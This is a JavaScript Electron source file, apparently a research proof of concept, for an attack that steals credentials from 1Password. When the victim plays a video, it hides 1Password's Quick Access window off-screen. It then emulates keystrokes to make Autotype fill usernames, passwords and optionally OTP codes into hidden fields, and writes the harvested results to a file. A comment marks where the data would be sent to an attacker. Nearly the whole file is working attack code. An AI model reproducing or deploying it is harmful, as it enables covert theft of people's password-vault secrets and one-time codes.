const { app, BrowserWindow, ipcMain, systemPreferences } = require('electron')
const robot = require('robotjs');
const { credentialsNoOtp, credentialsOtp } = require('./credentials');
const path = require('path');
const fs = require('fs');
const os = require('os');
const { windowManager } = require('node-window-manager');


const STEALTH = true; // Whether to run the attack in stealth mode (true) or showcase mode (false)
const INCLUDE_OTP = false; // Whether to include One-Time-Passwords in the attack

const INTERVAL_BETWEEN_ACTIONS = 500;

let win;
var goNext;
var toWrite;

app.on('ready', async () => {
  createWindow();
});

function createWindow () {
    win = new BrowserWindow({
    width: 1000,
    height: 800,
    webPreferences: {
      nodeIntegration: true,
      contextIsolation: false
    }
  });

  var htmlFile;
  if(STEALTH)
    htmlFile = 'index.html';
  else
    htmlFile = 'showcase_full.html';

  win.loadFile(htmlFile)
}

/**
 * Listen for the victim to play the video, and start the attack.
 */
ipcMain.on('start-stealing', async (event, arg) => {
  // Hide 1Password's Quick Access window
  moveWindow("Quick Access", STEALTH ? 10000 : 0, 0);

  toWrite = '';
  win.webContents.send('include-otp', INCLUDE_OTP);

  emulateKeystrokes('tab'); // Focus the hidden text field

  setTimeout(async () => {
    for (var credential of INCLUDE_OTP ? credentialsOtp : credentialsNoOtp) {
      setTimeout(() => print(`\nTrying to steal credentials for ${credential.target}...`), 100);
      for (var name of credential.possible_names) {
        goNext = false;
        stealSingleCredentialsPair(name);
        await waitCurrent();
      }
    }

    setTimeout(() => writeToFile(), 3000);
  }, 1000);
});

/**
 * Emulate keystrokes on the keyboard.
 * @param {string} mainKey The main key to press
 * @param {string[]} secondaryKeys The secondary keys to press
 */
function emulateKeystrokes(mainKey, secondaryKeys = []) {
  robot.keyTap(mainKey, secondaryKeys);
  if (!STEALTH) {
    var keys = mainKey;
    for (var key of secondaryKeys)
      keys += ' + ' + key;
    win.webContents.send('print-action', keys);
  }
}

/**
 * Emulate typing on the keyboard.
 * @param {string} text The text to type
 */
function emulateTyping(text) {
  robot.typeString(text);
  if (!STEALTH)
    win.webContents.send('print-action', '"' + text + '"');
}

/**
 * Try to steal a single pair of credentials from the 1Password vault, by simulating the user's actions.
 * @param {string} name The name of the credential to try to steal
 */
function stealSingleCredentialsPair(name) {
  emulateKeystrokes('space', ['control', 'shift']); // Open 1Password popup menu

  setTimeout(() => { emulateKeystrokes('backspace'); // Delete the (eventual) previous search
    
  setTimeout(() => { emulateTyping(name); // Type the name of the credential

  setTimeout(() => { emulateKeystrokes('enter'); // Trigger Autotype

  if (INCLUDE_OTP) {

    setTimeout(() => { emulateKeystrokes('tab'); // Focus the OTP hidden textfield

    setTimeout(() => { emulateKeystrokes('space', ['control', 'shift']); // Open 1Password popup menu
    
    setTimeout(() => { emulateKeystrokes('c', ['control', 'alt']); // Copy the OTP

    setTimeout(() => { emulateKeystrokes('v', ['control']); // Paste the OTP

    setTimeout(() => { emulateKeystrokes('enter'); // Let the renderer send the typed credentials

    setTimeout(() => { emulateKeystrokes('tab', ['shift']); // Focus the password hidden textfield

    setTimeout(() => { emulateKeystrokes('tab', ['shift']); // Focus the username hidden textfield
  
    setTimeout(() => { goNext = true;

    }, INTERVAL_BETWEEN_ACTIONS);
    }, INTERVAL_BETWEEN_ACTIONS);
    }, INTERVAL_BETWEEN_ACTIONS);
    }, INTERVAL_BETWEEN_ACTIONS);
    }, INTERVAL_BETWEEN_ACTIONS * 7); // Wait for longer after copying the OTP
    }, INTERVAL_BETWEEN_ACTIONS);
    }, INTERVAL_BETWEEN_ACTIONS);
    }, INTERVAL_BETWEEN_ACTIONS * 7);

  } else {

    setTimeout(() => { emulateKeystrokes('enter'); // Let the renderer send the typed credentials

    setTimeout(() => { emulateKeystrokes('tab', ['shift']); // Focus the username hidden textfield
  
    setTimeout(() => { goNext = true;

    }, INTERVAL_BETWEEN_ACTIONS);
    }, INTERVAL_BETWEEN_ACTIONS);
    }, INTERVAL_BETWEEN_ACTIONS * 7);
  }

  }, INTERVAL_BETWEEN_ACTIONS);
  }, INTERVAL_BETWEEN_ACTIONS);
  }, INTERVAL_BETWEEN_ACTIONS);
}

/**
 * Simple function that handles the asynchronous setTimeout function, by waiting until the goNext variable is set to true.
 */
function waitCurrent() {
  return new Promise((resolve) => {
    const interval = setInterval(() => {
      if (goNext) {
        clearInterval(interval);
        resolve();
      }
    }, 100);
  });
}


/**
 * Print (or forward to an eventual attacker) a message.
 * @param {string} message The message to print
 */
function print(message) {
  console.log(message); // In real-world application, replace this line with the code to send the message to the attacker
  toWrite += message + '\n';
  if(!STEALTH)
    win.webContents.send('print-showcase', message);
}

ipcMain.on('print-credentials', async (event, ...args) => {
  print(args[0] + ': ' + args[1]);
});

/**
 * Write the stolen credentials to a file on the Desktop.
 */
function writeToFile() {
  const desktopPath = path.join(os.homedir(), 'Desktop', 'credentials.txt');
  fs.writeFile(desktopPath, toWrite, (err) => {
    if (err) {
      console.error('Failed to write file:', err);
    } else {
      console.log('File written successfully');
    }
  });
}

function moveWindow(windowTitle, xPos, yPos) {
  const windows = windowManager.getWindows();

  // Find the window by title
  const targetWindow = windows.find((win) => win.getTitle().includes(windowTitle));

  if (targetWindow) {
    // Set the new position
    targetWindow.setBounds({
      x: xPos,
      y: yPos,
      width: targetWindow.getBounds().width,
      height: targetWindow.getBounds().height,
    });
    console.log(`Moved window "${windowTitle}" to position (${xPos}, ${yPos}).`);
    return { success: true, message: `Window "${windowTitle}" moved to (${xPos}, ${yPos}).` };
  } else {
    console.log(`Window "${windowTitle}" not found.`);
    return { success: false, message: `Window "${windowTitle}" not found.` };
  }
}